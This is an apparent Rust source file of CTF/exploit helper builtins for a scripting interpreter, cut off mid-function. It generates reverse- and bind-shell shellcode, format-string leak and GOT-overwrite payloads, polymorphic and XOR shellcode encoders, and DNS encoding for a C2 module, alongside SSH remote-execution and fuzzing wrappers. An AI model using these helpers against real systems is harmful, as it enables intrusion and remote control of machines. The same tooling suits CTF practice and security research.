//! CTF helper builtins.
//!
//! This module is a conflict-free extension point for CTF/exploit helper
//! functions. The interpreter calls `try_ctf_builtin` as a fallback before
//! raising "Unknown function", so new helpers can be added here without
//! touching the main interpreter dispatch.
//!
//! Contract: return `Some(Ok(value))` when the function is handled,
//! `Some(Err(msg))` on a handled-but-failed call, and `None` when this
//! module does not know `name` (the interpreter then continues its lookup).
//!
//! Keep helpers deterministic and side-effect-light where possible. Naming:
//! use plain descriptive names; no "AI"/"LLM" wording.

use crate::interpreter::Value;
use std::collections::HashMap;

pub fn try_ctf_builtin(
    name: &str,
    args: &[Value],
    kwargs: &HashMap<String, Value>,
) -> Option<Result<Value, String>> {
    match name {
        // ssh_connect(host, user, password, port=22): password SSH session.
        "ssh_connect" => {
            let host = match kwargs.get("host").or_else(|| args.get(0)) {
                Some(v) => v.to_string(),
                None => return Some(Err("ssh_connect() requires host".to_string())),
            };
            let user = match kwargs.get("user").or_else(|| args.get(1)) {
                Some(v) => v.to_string(),
                None => return Some(Err("ssh_connect() requires user".to_string())),
            };
            let password = match kwargs.get("password").or_else(|| args.get(2)) {
                Some(v) => v.to_string(),
                None => return Some(Err("ssh_connect() requires password".to_string())),
            };
            let port = match kwargs.get("port").or_else(|| args.get(3)) {
                Some(Value::Number(n)) => *n as u16,
                Some(Value::String(s)) => s.trim().parse::<u16>().unwrap_or(22),
                _ => 22,
            };
            match crate::ssh_tools::ssh_connect(&host, port, &user, &password) {
                Ok(id) => Some(Ok(Value::Number(id as i64))),
                Err(e) => Some(Err(e)),
            }
        }

        // connect_ssh(host, port, user, password): the original spelling, kept
        // for scripts written before ssh_connect (port is the 2nd argument).
        "connect_ssh" => {
            let host = match kwargs.get("host").or_else(|| args.get(0)) {
                Some(v) => v.to_string(),
                None => return Some(Err("connect_ssh() requires host".to_string())),
            };
            let port = match kwargs.get("port").or_else(|| args.get(1)) {
                Some(Value::Number(n)) => *n as u16,
                Some(Value::String(s)) => s.trim().parse::<u16>().unwrap_or(22),
                _ => 22,
            };
            let user = match kwargs.get("user").or_else(|| args.get(2)) {
                Some(v) => v.to_string(),
                None => return Some(Err("connect_ssh() requires user".to_string())),
            };
            let password = match kwargs.get("password").or_else(|| args.get(3)) {
                Some(v) => v.to_string(),
                None => return Some(Err("connect_ssh() requires password".to_string())),
            };
            match crate::ssh_tools::ssh_connect(&host, port, &user, &password) {
                Ok(id) => Some(Ok(Value::Number(id as i64))),
                Err(e) => Some(Err(e)),
            }
        }

        // connect_ssh_key(host, port, user, key_path, passphrase=None): SSH
        // with private-key authentication. passphrase is optional and may be
        // passed positionally or as a keyword.
        "connect_ssh_key" => {
            let host = match kwargs.get("host").or_else(|| args.get(0)) {
                Some(v) => v.to_string(),
                None => return Some(Err("connect_ssh_key() requires host".to_string())),
            };
            let port = match kwargs.get("port").or_else(|| args.get(1)) {
                Some(Value::Number(n)) => *n as u16,
                Some(Value::String(s)) => s.trim().parse::<u16>().unwrap_or(22),
                _ => 22,
            };
            let user = match kwargs.get("user").or_else(|| args.get(2)) {
                Some(v) => v.to_string(),
                None => return Some(Err("connect_ssh_key() requires user".to_string())),
            };
            let key_path = match kwargs.get("key_path").or_else(|| args.get(3)) {
                Some(v) => v.to_string(),
                None => return Some(Err("connect_ssh_key() requires a key path".to_string())),
            };
            let passphrase = match kwargs.get("passphrase").or_else(|| args.get(4)) {
                Some(Value::String(s)) if !s.is_empty() => Some(s.clone()),
                _ => None,
            };
            match crate::ssh_tools::ssh_connect_key(
                &host,
                port,
                &user,
                &key_path,
                passphrase.as_deref(),
            ) {
                Ok(id) => Some(Ok(Value::Number(id as i64))),
                Err(e) => Some(Err(e)),
            }
        }

        // ida_functions(binary): run IDA headless and list recovered functions.
        "ida_functions" => {
            let binary = match kwargs.get("binary").or_else(|| args.get(0)) {
                Some(v) => v.to_string(),
                None => return Some(Err("ida_functions() requires a binary path".to_string())),
            };
            match crate::re_tools::ida_functions(&binary) {
                Ok(lines) => Some(Ok(Value::List(
                    lines.into_iter().map(Value::String).collect(),
                ))),
                Err(e) => Some(Err(e)),
            }
        }

        // ida_disasm(binary, address): run IDA headless and disassemble one line.
        "ida_disasm" => {
            let binary = match kwargs.get("binary").or_else(|| args.get(0)) {
                Some(v) => v.to_string(),
                None => return Some(Err("ida_disasm() requires a binary path".to_string())),
            };
            let addr = match kwargs.get("address").or_else(|| args.get(1)) {
                Some(Value::Number(n)) => *n as u64,
                _ => return Some(Err("ida_disasm() requires a numeric address".to_string())),
            };
            match crate::re_tools::ida_disasm(&binary, addr) {
                Ok(line) => Some(Ok(Value::String(line))),
                Err(e) => Some(Err(e)),
            }
        }

        // fuzz(binary, seed, iterations): mutate inputs and run the binary on
        // each, reporting the inputs that crashed it. The seed is a list of
        // bytes values; iterations caps how many mutations to try.
        "fuzz" => {
            let binary = match kwargs.get("binary").or_else(|| args.get(0)) {
                Some(v) => v.to_string(),
                None => return Some(Err("fuzz() requires a binary path".to_string())),
            };
            let seed: Vec<Vec<u8>> = match kwargs.get("seed").or_else(|| args.get(1)) {
                Some(Value::List(items)) => items
                    .iter()
                    .map(|it| match it {
                        Value::Bytes(b) => b.clone(),
                        Value::String(s) => s.as_bytes().to_vec(),
                        _ => Vec::new(),
                    })
                    .filter(|b| !b.is_empty())
                    .collect(),
                _ => Vec::new(),
            };
            let iterations = match kwargs.get("iterations").or_else(|| args.get(2)) {
                Some(Value::Number(n)) => *n as usize,
                _ => 1000,
            };

            let mut fuzzer = crate::fuzzer::Fuzzer::new(seed);
            let crashes = fuzzer.fuzz(iterations, |input: &[u8]| -> Result<(), String> {
                use std::io::Write;
                use std::process::{Command, Stdio};
                let mut child = Command::new(&binary)
                    .stdin(Stdio::piped())
                    .stdout(Stdio::null())
                    .stderr(Stdio::null())
                    .spawn()
                    .map_err(|e| format!("spawn {binary}: {e}"))?;
                {
                    let stdin = child.stdin.as_mut().ok_or("no stdin")?;
                    stdin.write_all(input).map_err(|e| format!("write: {e}"))?;
                }
                let status = child.wait().map_err(|e| format!("wait: {e}"))?;
                // On Unix a signal-killed process has no exit code.
                if status.code().is_none() {
                    Err("signal".to_string())
                } else {
                    Ok(())
                }
            });

            let out: Vec<Value> = crashes
                .into_iter()
                .map(|c| {
                    let mut m = HashMap::new();
                    m.insert("input".to_string(), Value::Bytes(c.input));
                    m.insert("reason".to_string(), Value::String(c.reason));
                    Value::Map(m)
                })
                .collect();
            Some(Ok(Value::List(out)))
        }

        // dns_encode(data): base32-encode bytes into a DNS query label.
        "dns_encode" => {
            let data = match kwargs.get("data").or_else(|| args.get(0)) {
                Some(Value::Bytes(b)) => b.clone(),
                Some(Value::String(s)) => s.as_bytes().to_vec(),
                _ => return Some(Err("dns_encode() requires bytes".to_string())),
            };
            match crate::c2_tools::dns::encode_dns_query(&data) {
                Ok(label) => Some(Ok(Value::String(label))),
                Err(e) => Some(Err(e)),
            }
        }

        // dns_decode(label): decode a DNS query label back into bytes.
        "dns_decode" => {
            let label = match kwargs.get("label").or_else(|| args.get(0)) {
                Some(v) => v.to_string(),
                None => return Some(Err("dns_decode() requires a label".to_string())),
            };
            match crate::c2_tools::dns::decode_dns_response(&label) {
                Ok(data) => Some(Ok(Value::Bytes(data))),
                Err(e) => Some(Err(e)),
            }
        }

        // ssh_run(id, command): the original spelling; returns the combined
        // output string (kept for scripts written before ssh_exec).
        "ssh_run" => {
            let id = match kwargs.get("id").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n as u64,
                _ => return Some(Err("ssh_run() requires a session id".to_string())),
            };
            let cmd = match kwargs.get("cmd").or_else(|| args.get(1)) {
                Some(v) => v.to_string(),
                None => return Some(Err("ssh_run() requires a command".to_string())),
            };
            match crate::ssh_tools::ssh_exec(id, &cmd) {
                Ok((_, stdout, stderr)) => {
                    Some(Ok(Value::String(if stderr.is_empty() {
                        stdout
                    } else {
                        format!("{}{}", stdout, stderr)
                    })))
                }
                Err(e) => Some(Err(e)),
            }
        }

        // ssh_exec(id, command): run a command, return {exit, stdout, stderr}.
        "ssh_exec" => {
            let id = match kwargs.get("id").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n as u64,
                _ => return Some(Err("ssh_exec() requires a session id".to_string())),
            };
            let cmd = match kwargs.get("cmd").or_else(|| args.get(1)) {
                Some(v) => v.to_string(),
                None => return Some(Err("ssh_exec() requires a command".to_string())),
            };
            match crate::ssh_tools::ssh_exec(id, &cmd) {
                Ok((code, stdout, stderr)) => {
                    let mut m = HashMap::new();
                    m.insert("exit".to_string(), Value::Number(code as i64));
                    m.insert("stdout".to_string(), Value::String(stdout));
                    m.insert("stderr".to_string(), Value::String(stderr));
                    Some(Ok(Value::Map(m)))
                }
                Err(e) => Some(Err(e)),
            }
        }

        // ssh_shell(id, command): run a command in a PTY, return {exit, output}.
        "ssh_shell" => {
            let id = match kwargs.get("id").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n as u64,
                _ => return Some(Err("ssh_shell() requires a session id".to_string())),
            };
            let cmd = match kwargs.get("cmd").or_else(|| args.get(1)) {
                Some(v) => v.to_string(),
                None => return Some(Err("ssh_shell() requires a command".to_string())),
            };
            match crate::ssh_tools::ssh_shell(id, &cmd) {
                Ok((code, output)) => {
                    let mut m = HashMap::new();
                    m.insert("exit".to_string(), Value::Number(code as i64));
                    m.insert("output".to_string(), Value::String(output));
                    Some(Ok(Value::Map(m)))
                }
                Err(e) => Some(Err(e)),
            }
        }

        // ssh_interact(id, interactions, timeout=30000): drive an interactive
        // remote shell, where interactions is [[pattern, response], ...].
        "ssh_interact" => {
            let id = match kwargs.get("id").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n as u64,
                _ => return Some(Err("ssh_interact() requires a session id".to_string())),
            };
            let interactions = match kwargs.get("interactions").or_else(|| args.get(1)) {
                Some(Value::List(items)) => {
                    let mut pairs = Vec::new();
                    for item in items {
                        if let Value::List(pair) = item {
                            if pair.len() >= 2 {
                                pairs.push((pair[0].to_string(), pair[1].to_string()));
                            }
                        }
                    }
                    pairs
                }
                _ => return Some(Err("ssh_interact() requires a list of [pattern, response] pairs".to_string())),
            };
            let timeout_ms = match kwargs.get("timeout").or_else(|| args.get(2)) {
                Some(Value::Number(n)) => *n as u64,
                _ => 30000,
            };
            match crate::ssh_tools::ssh_interact(id, &interactions, timeout_ms) {
                Ok(output) => Some(Ok(Value::String(output))),
                Err(e) => Some(Err(e)),
            }
        }

        // ssh_upload(id, local, remote): upload a local file over the session.
        "ssh_upload" => {
            let id = match kwargs.get("id").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n as u64,
                _ => return Some(Err("ssh_upload() requires a session id".to_string())),
            };
            let local = match kwargs
                .get("local")
                .or_else(|| kwargs.get("local_path"))
                .or_else(|| args.get(1))
            {
                Some(v) => v.to_string(),
                None => return Some(Err("ssh_upload() requires a local path".to_string())),
            };
            let remote = match kwargs
                .get("remote")
                .or_else(|| kwargs.get("remote_path"))
                .or_else(|| args.get(2))
            {
                Some(v) => v.to_string(),
                None => return Some(Err("ssh_upload() requires a remote path".to_string())),
            };
            match crate::ssh_tools::ssh_upload(id, &local, &remote) {
                Ok(()) => Some(Ok(Value::Null)),
                Err(e) => Some(Err(e)),
            }
        }

        // ssh_download(id, remote, local): download a remote file over the session.
        "ssh_download" => {
            let id = match kwargs.get("id").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n as u64,
                _ => return Some(Err("ssh_download() requires a session id".to_string())),
            };
            let remote = match kwargs
                .get("remote")
                .or_else(|| kwargs.get("remote_path"))
                .or_else(|| args.get(1))
            {
                Some(v) => v.to_string(),
                None => return Some(Err("ssh_download() requires a remote path".to_string())),
            };
            let local = match kwargs
                .get("local")
                .or_else(|| kwargs.get("local_path"))
                .or_else(|| args.get(2))
            {
                Some(v) => v.to_string(),
                None => return Some(Err("ssh_download() requires a local path".to_string())),
            };
            match crate::ssh_tools::ssh_download(id, &remote, &local) {
                Ok(()) => Some(Ok(Value::Null)),
                Err(e) => Some(Err(e)),
            }
        }

        // ssh_close(id): close and forget a session.
        "ssh_close" => {
            let id = match kwargs.get("id").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n as u64,
                _ => return Some(Err("ssh_close() requires a session id".to_string())),
            };
            match crate::ssh_tools::ssh_close(id) {
                Ok(()) => Some(Ok(Value::Null)),
                Err(e) => Some(Err(e)),
            }
        }

        // fmtstr_leak_stack(count=20): payload that dumps `count` stack slots.
        "fmtstr_leak_stack" => {
            let count = match kwargs.get("count").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n as usize,
                _ => 20,
            };
            let mut s = String::new();
            for i in 1..=count {
                s.push_str(&format!("%{}$p.", i));
            }
            Some(Ok(Value::String(s)))
        }

        // shellcode_reverse_tcp(host, port, arch="x64"): connect-back shellcode.
        "shellcode_reverse_tcp" => {
            let host = kwargs
                .get("host")
                .or_else(|| kwargs.get("lhost"))
                .or_else(|| args.get(0))
                .map(|v| v.to_string())
                .unwrap_or_else(|| "127.0.0.1".to_string());
            let port = match kwargs
                .get("port")
                .or_else(|| kwargs.get("lport"))
                .or_else(|| args.get(1))
            {
                Some(Value::Number(n)) => *n,
                Some(Value::String(s)) => s.trim().parse().unwrap_or(4444),
                _ => 4444,
            };
            let arch = kwargs
                .get("arch")
                .or_else(|| args.get(2))
                .map(|v| v.to_string())
                .unwrap_or_else(|| "x64".to_string());
            let a = match crate::shellcode_library::parse_arch(&arch) {
                Ok(a) => a,
                Err(e) => return Some(Err(e)),
            };
            let payload = match crate::shellcode_library::parse_payload("reverse_tcp") {
                Ok(p) => p,
                Err(e) => return Some(Err(e)),
            };
            let lib = crate::shellcode_library::ShellcodeLibrary::new();
            let mut params = HashMap::new();
            params.insert("lhost".to_string(), host);
            params.insert("lport".to_string(), port.to_string());
            match lib.get_with_params(a, payload, &params) {
                Ok(sc) => Some(Ok(Value::Bytes(sc))),
                Err(e) => Some(Err(format!("reverse_tcp shellcode unavailable: {}", e))),
            }
        }

        // check_kernel_protections(): report common kernel mitigations as a map.
        "check_kernel_protections" => {
            let read = |path: &str| {
                std::fs::read_to_string(path)
                    .ok()
                    .map(|s| s.trim().to_string())
            };
            let mut m = HashMap::new();
            m.insert(
                "kaslr".to_string(),
                Value::String(
                    read("/proc/sys/kernel/randomize_va_space").unwrap_or_else(|| "unknown".into()),
                ),
            );
            m.insert(
                "dmesg_restrict".to_string(),
                Value::String(
                    read("/proc/sys/kernel/dmesg_restrict").unwrap_or_else(|| "unknown".into()),
                ),
            );
            m.insert(
                "kptr_restrict".to_string(),
                Value::String(
                    read("/proc/sys/kernel/kptr_restrict").unwrap_or_else(|| "unknown".into()),
                ),
            );
            // SMEP/SMAP: reported by the CPU flag line in /proc/cpuinfo.
            let cpu_flags = read("/proc/cpuinfo").unwrap_or_default();
            let has_flag = |flag: &str| {
                cpu_flags
                    .lines()
                    .find(|l| l.starts_with("flags"))
                    .map(|l| l.split_whitespace().any(|f| f == flag))
            };
            let flag_state = |present: Option<bool>| match present {
                Some(true) => "enabled",
                Some(false) => "disabled",
                None => "unknown",
            };
            m.insert(
                "smep".to_string(),
                Value::String(flag_state(has_flag("smep")).into()),
            );
            m.insert(
                "smap".to_string(),
                Value::String(flag_state(has_flag("smap")).into()),
            );
            // KPTI: the meltdown vulnerability file names "PTI" when KPTI is on.
            let kpti = match read("/sys/devices/system/cpu/vulnerabilities/meltdown") {
                Some(s) if s.contains("PTI") => "enabled".to_string(),
                Some(_) => "disabled".to_string(),
                None => "unknown".to_string(),
            };
            m.insert("kpti".to_string(), Value::String(kpti));
            Some(Ok(Value::Map(m)))
        }

        // chain_set_debug(chain, on): set a debug flag on an exploit-chain map.
        "chain_set_debug" => {
            let mut chain = match args.get(0) {
                Some(Value::Map(m)) => m.clone(),
                _ => return Some(Err("chain_set_debug() requires an exploit-chain map".into())),
            };
            let on = matches!(args.get(1), Some(Value::Number(n)) if *n != 0);
            chain.insert("debug".to_string(), Value::Number(on as i64));
            Some(Ok(Value::Map(chain)))
        }

        // fmtstr_dump(start=1, count=20): labeled payload dumping `count` slots.
        "fmtstr_dump" => {
            let start = match kwargs.get("start").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n as usize,
                _ => 1,
            };
            let count = match kwargs.get("count").or_else(|| args.get(1)) {
                Some(Value::Number(n)) => *n as usize,
                _ => 20,
            };
            let mut s = String::new();
            for off in start..start.saturating_add(count) {
                s.push_str(&format!("[{}] %{}$p ", off, off));
            }
            Some(Ok(Value::String(s)))
        }

        // fmtstr_write(address, value, offset): bytes writing `value` at `address`.
        "fmtstr_write" => {
            let address = match kwargs.get("address").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n as u64,
                _ => return Some(Err("fmtstr_write() requires an address argument".into())),
            };
            let value = match kwargs.get("value").or_else(|| args.get(1)) {
                Some(Value::Number(n)) => *n as u64,
                _ => return Some(Err("fmtstr_write() requires a value argument".into())),
            };
            let offset = match kwargs.get("offset").or_else(|| args.get(2)) {
                Some(Value::Number(n)) => *n as usize,
                _ => return Some(Err("fmtstr_write() requires an offset argument".into())),
            };
            Some(Ok(Value::Bytes(crate::fmtstr_tools::fmtstr_write(
                address, value, offset,
            ))))
        }

        // fmtstr_got_overwrite(got, target, offset): write `target` into GOT slot.
        "fmtstr_got_overwrite" => {
            let got = match kwargs.get("got").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n as u64,
                _ => return Some(Err("fmtstr_got_overwrite() requires a got address".into())),
            };
            let target = match kwargs.get("target").or_else(|| args.get(1)) {
                Some(Value::Number(n)) => *n as u64,
                _ => {
                    return Some(Err(
                        "fmtstr_got_overwrite() requires a target address".into()
                    ))
                }
            };
            let offset = match kwargs.get("offset").or_else(|| args.get(2)) {
                Some(Value::Number(n)) => *n as usize,
                _ => {
                    return Some(Err(
                        "fmtstr_got_overwrite() requires an offset argument".into()
                    ))
                }
            };
            Some(Ok(Value::Bytes(crate::fmtstr_tools::fmtstr_write(
                got, target, offset,
            ))))
        }

        // fmtstr_payload(offset, writes, arch="x64"): multi-write payload bytes.
        "fmtstr_payload" => {
            let offset = match kwargs.get("offset").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n as usize,
                _ => return Some(Err("fmtstr_payload() requires an offset argument".into())),
            };
            let writes: Vec<(u64, u64)> = match kwargs.get("writes").or_else(|| args.get(1)) {
                Some(Value::Map(w)) => w
                    .iter()
                    .map(|(k, v)| {
                        let t = k.trim();
                        let addr = t
                            .strip_prefix("0x")
                            .or_else(|| t.strip_prefix("0X"))
                            .and_then(|h| u64::from_str_radix(h, 16).ok())
                            .or_else(|| t.parse::<u64>().ok())
                            .unwrap_or(0);
                        let value = match v {
                            Value::Number(n) => *n as u64,
                            _ => 0,
                        };
                        (addr, value)
                    })
                    .collect(),
                _ => Vec::new(),
            };
            let arch = match kwargs
                .get("arch")
                .or_else(|| args.get(2))
                .map(|v| v.to_string())
                .as_deref()
            {
                Some("x86") => crate::format_string::Architecture::X86,
                _ => crate::format_string::Architecture::X64,
            };
            match crate::format_string::create_format_string_payload(offset, writes, arch) {
                Ok(p) => Some(Ok(Value::Bytes(p))),
                Err(e) => Some(Err(format!("fmtstr_payload() failed: {}", e))),
            }
        }

        // fmtstr_analyze(binary): list dangerous sinks + a recommended workflow.
        "fmtstr_analyze" => {
            let binary = match kwargs.get("binary").or_else(|| args.get(0)) {
                Some(v) => v.to_string(),
                None => return Some(Err("fmtstr_analyze() requires a binary path".into())),
            };
            println!("[fmtstr] analyzing {} for format string sinks", binary);
            println!("  dangerous: printf, fprintf, sprintf, snprintf");
            println!("             vprintf, vfprintf, vsprintf, vsnprintf, syslog");
            println!("  workflow:  find offset -> leak -> overwrite GOT -> chain");
            Some(Ok(Value::Null))
        }

        // shellcode_bind_tcp(lport, arch="x64"): listen-for-connect shellcode.
        "shellcode_bind_tcp" => {
            let lport = match kwargs
                .get("lport")
                .or_else(|| kwargs.get("port"))
                .or_else(|| args.get(0))
            {
                Some(Value::Number(n)) => *n,
                Some(Value::String(s)) => s.trim().parse().unwrap_or(4444),
                _ => 4444,
            };
            let arch = kwargs
                .get("arch")
                .or_else(|| args.get(1))
                .map(|v| v.to_string())
                .unwrap_or_else(|| "x64".to_string());
            let a = match crate::shellcode_library::parse_arch(&arch) {
                Ok(a) => a,
                Err(e) => return Some(Err(e)),
            };
            let lib = crate::shellcode_library::ShellcodeLibrary::new();
            let mut params = HashMap::new();
            params.insert("lport".to_string(), lport.to_string());
            match lib.get_with_params(a, crate::shellcode_library::Payload::ShellBindTcp, &params) {
                Ok(sc) => Some(Ok(Value::Bytes(sc))),
                Err(e) => Some(Err(format!("bind_tcp shellcode unavailable: {}", e))),
            }
        }

        // nop_sled(size, polymorphic="true"): NOP sled bytes, static or varied.
        "nop_sled" => {
            let size = match kwargs.get("size").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n as usize,
                _ => return Some(Err("nop_sled() requires a size argument".into())),
            };
            let polymorphic = kwargs
                .get("polymorphic")
                .map(|v| v.to_string())
                .map(|s| s == "true" || s == "1")
                .unwrap_or(false);
            let nops = if polymorphic {
                crate::shellcode_encoders::polymorphic_nop_sled(size)
            } else {
                crate::shellcode_encoders::nop_sled(size)
            };
            Some(Ok(Value::Bytes(nops)))
        }

        // shellcode_encode(bytes, encoder="xor", key=, bad_chars=): encode shellcode.
        "shellcode_encode" => {
            let shellcode = match args.get(0) {
                Some(Value::Bytes(b)) => b.clone(),
                _ => {
                    return Some(Err(
                        "shellcode_encode() requires shellcode bytes as first argument".into(),
                    ))
                }
            };
            let encoder_type = kwargs
                .get("encoder")
                .or_else(|| args.get(1))
                .map(|v| v.to_string())
                .unwrap_or_else(|| "xor".to_string());
            let mut encoder = crate::shellcode_encoders::ShellcodeEncoder::new(shellcode.clone());
            if let Some(Value::List(bad)) = kwargs.get("bad_chars") {
                let bytes: Vec<u8> = bad
                    .iter()
                    .filter_map(|v| match v {
                        Value::Number(n) => Some(*n as u8),
                        _ => None,
                    })
                    .collect();
                encoder.set_bad_chars(bytes);
            }
            let encoded = match encoder_type.as_str() {
                "xor" => {
                    let key = match kwargs.get("key") {
                        Some(Value::Number(k)) => *k as u8,
                        _ => match encoder.find_xor_key() {
                            Some(k) => k,
                            None => {
                                return Some(Err(
                                    "shellcode_encode(): no XOR key avoids the bad chars".into(),
                                ))
                            }
                        },
                    };
                    match encoder.xor_encode(key) {
                        Ok(v) => v,
                        Err(e) => return Some(Err(e)),
                    }
                }
                "alphanumeric" | "alnum" => match encoder.alphanumeric_encode() {
                    Ok(v) => v,
                    Err(e) => return Some(Err(e)),
                },
                "unicode" => encoder.unicode_encode(),
                "base64" => encoder.base64_encode().into_bytes(),
                "url" => encoder.url_encode().into_bytes(),
                "polymorphic" => {
                    let density = match kwargs.get("density") {
                        Some(Value::Number(n)) => *n as f32 / 100.0,
                        _ => 0.3,
                    };
                    crate::shellcode_encoders::polymorphic_encode(&shellcode, density)
                }
                other => {
                    return Some(Err(format!(
                        "shellcode_encode(): unknown encoder '{}'",
                        other
                    )))
                }
            };
            Some(Ok(Value::Bytes(encoded)))
        }

        // shellcode_list(): print the bundled shellcode catalog.
        "shellcode_list" => {
            let db = crate::shellcode_db::get_shellcode_db();
            println!("[shellcode] available payloads:");
            for entry in db.list() {
                println!(
                    "  {} - {} ({} bytes, {})",
                    entry.name,
                    entry.description,
                    entry.bytes.len(),
                    entry.arch
                );
            }
            Some(Ok(Value::Null))
        }

        // chain_checkpoint(chain, label): snapshot marker at the current depth.
        "chain_checkpoint" => {
            let steps = match args.get(0) {
                Some(Value::Map(m)) => match m.get("steps") {
                    Some(Value::List(l)) => l.len() as i64,
                    _ => 0,
                },
                _ => {
                    return Some(Err(
                        "chain_checkpoint() requires an exploit-chain map".into()
                    ))
                }
            };
            let label = args.get(1).map(|v| v.to_string()).unwrap_or_default();
            let mut cp = HashMap::new();
            cp.insert("label".to_string(), Value::String(label));
            cp.insert("steps".to_string(), Value::Number(steps));
            Some(Ok(Value::Map(cp)))
        }

        // chain_store(chain, key, value): return the chain with value saved + logged.
        "chain_store" => {
            let mut chain = match args.get(0) {
                Some(Value::Map(m)) => m.clone(),
                _ => return Some(Err("chain_store() requires an exploit-chain map".into())),
            };
            let key = match args.get(1) {
                Some(v) => v.to_string(),
                None => return Some(Err("chain_store() requires a key".into())),
            };
            let value = args.get(2).cloned().unwrap_or(Value::Null);
            let mut store = match chain.get("store") {
                Some(Value::Map(m)) => m.clone(),
                _ => HashMap::new(),
            };
            store.insert(key.clone(), value);
            chain.insert("store".to_string(), Value::Map(store));
            if let Some(Value::List(steps)) = chain.get_mut("steps") {
                steps.push(Value::String(format!("store:{}", key)));
            }
            Some(Ok(Value::Map(chain)))
        }

        // chain_get(chain, key): fetch a stored value, or Null when absent.
        "chain_get" => {
            let chain = match args.get(0) {
                Some(Value::Map(m)) => m,
                _ => return Some(Err("chain_get() requires an exploit-chain map".into())),
            };
            let key = match args.get(1) {
                Some(v) => v.to_string(),
                None => return Some(Err("chain_get() requires a key".into())),
            };
            let value = match chain.get("store") {
                Some(Value::Map(store)) => store.get(&key).cloned().unwrap_or(Value::Null),
                _ => Value::Null,
            };
            Some(Ok(value))
        }

        // chain_rewind(chain, checkpoint): truncate steps back to the checkpoint depth.
        "chain_rewind" => {
            let mut chain = match args.get(0) {
                Some(Value::Map(m)) => m.clone(),
                _ => return Some(Err("chain_rewind() requires an exploit-chain map".into())),
            };
            let depth = match args.get(1) {
                Some(Value::Map(cp)) => match cp.get("steps") {
                    Some(Value::Number(n)) => *n as usize,
                    _ => 0,
                },
                _ => {
                    return Some(Err(
                        "chain_rewind() requires a checkpoint from chain_checkpoint()".into(),
                    ))
                }
            };
            if let Some(Value::List(steps)) = chain.get_mut("steps") {
                if depth <= steps.len() {
                    steps.truncate(depth);
                }
            }
            Some(Ok(Value::Map(chain)))
        }

        // chain_save_state(chain, path): write the chain state to a JSON file.
        "chain_save_state" => {
            let chain = match args.get(0) {
                Some(v @ Value::Map(_)) => v,
                _ => {
                    return Some(Err(
                        "chain_save_state() requires an exploit-chain map".into()
                    ))
                }
            };
            let path = match args.get(1) {
                Some(v) => v.to_string(),
                None => return Some(Err("chain_save_state() requires an output path".into())),
            };
            let json = value_to_json(chain);
            let text = serde_json::to_string_pretty(&json).unwrap_or_else(|_| "{}".to_string());
            match std::fs::write(&path, text) {
                Ok(()) => Some(Ok(Value::String(path))),
                Err(e) => Some(Err(format!(
                    "chain_save_state() could not write {}: {}",
                    path, e
                ))),
            }
        }

        // open(path, mode="r"): open a file/device, returning its raw fd (unix).
        "open" => {
            let path = match kwargs.get("path").or_else(|| args.get(0)) {
                Some(v) => v.to_string(),
                None => return Some(Err("open() requires a path argument".into())),
            };
            let mode = kwargs
                .get("mode")
                .or_else(|| args.get(1))
                .map(|v| v.to_string())
                .unwrap_or_else(|| "r".to_string());
            Some(open_fd(&path, &mode))
        }

        // close(fd): close a raw file descriptor opened with open().
        "close" => {
            let fd = match kwargs.get("fd").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n,
                _ => return Some(Err("close() requires a numeric file descriptor".into())),
            };
            Some(close_fd(fd))
        }

        // ioctl(fd, request, arg=0): issue a device ioctl, returning its result (unix).
        "ioctl" => {
            let fd = match kwargs.get("fd").or_else(|| args.get(0)) {
                Some(Value::Number(n)) => *n,
                _ => return Some(Err("ioctl() requires a numeric file descriptor".into())),
            };
            let request = match kwargs.get("request").or_else(|| args.get(1)) {
                Some(Value::Number(n)) => *n,
                _ => return Some(Err("ioctl() requires a numeric request code".into())),
            };
            let arg = match kwargs.get("arg").or_else(|| args.get(2)) {
                Some(Value::Number(n)) => *n,
                Some(_) => {
                    return Some(Err(
                        "ioctl() arg must be numeric; struct arguments are not supported".into(),
                    ))
                }
                None => 0,
            };
            Some(do_ioctl(fd, request, arg))
        }

        // getuid(): the caller's real user id (unix).
        "getuid" => Some(get_uid()),

        // flat_pack(list): pack numbers/bytes/strings into a flat byte buffer.
        // Numbers become little-endian 64-bit words (same layout as flat()).
        "flat_pack" => {
            let items = match args.get(0) {
                Some(Value::List(l)) => l,
                _ => return Some(Err("flat_pack() requires a single list argument".into())),
            };
            let mut out: Vec<u8> = Vec::new();
            for it in items {
                match it {
                    Value::Number(n) => out.extend_from_slice(&(*n as u64).to_le_bytes()),
                    Value::Bytes(b) => out.extend_from_slice(b),
                    Value::String(s) => out.extend_from_slice(s.as_bytes()),
                    other => {
                        return Some(Err(format!(
                            "flat_pack() items must be number, bytes, or string (got {:?})",
                            other
                        )))
                    }
                }
            }
            Some(Ok(Value::Bytes(out)))
        }

        // build_leak_payload(binary, offset): padding of `offset` bytes followed by
        // a stack-leak format string. Deterministic; `binary` is accepted for API
        // parity but the payload itself does not depend on reading it.
        "build_leak_payload" => {
            let _binary = kwargs
                .get("binary")
                .or_else(|| args.get(0))
                .map(|v| v.to_string());
            let offset = match kwargs.get("offset").or_else(|| args.get(1)) {
                Some(Value::Number(n)) => *n as usize,
                _ => {
                    return Some(Err(
                        "build_leak_payload() requires an offset argument".into()
                    ))
                }
            };
            let mut out: Vec<u8> = vec![b'A'; offset];
            for i in 1..=20usize {
                out.extend_from_slice(format!("%{}$p.", i).as_bytes());
            }
            Some(Ok(Value::Bytes(out)))
        }

        // pop_rdi(binary): the `pop rdi; ret` gadget address, or an honest
        // "not found" error. Never an invented address.
        "pop_rdi" => {
            let path = match kwargs.get("binary").or_else(|| args.get(0)) {
                Some(value) => value.to_string(),
                None => return Some(Err("pop_rdi() requires a binary path".to_string())),
            };
            match first_gadget(&path, "pop rdi; ret") {
                Ok(Some(address)) => Some(Ok(Value::Number(address as i64))),
                Ok(None) => Some(Err(
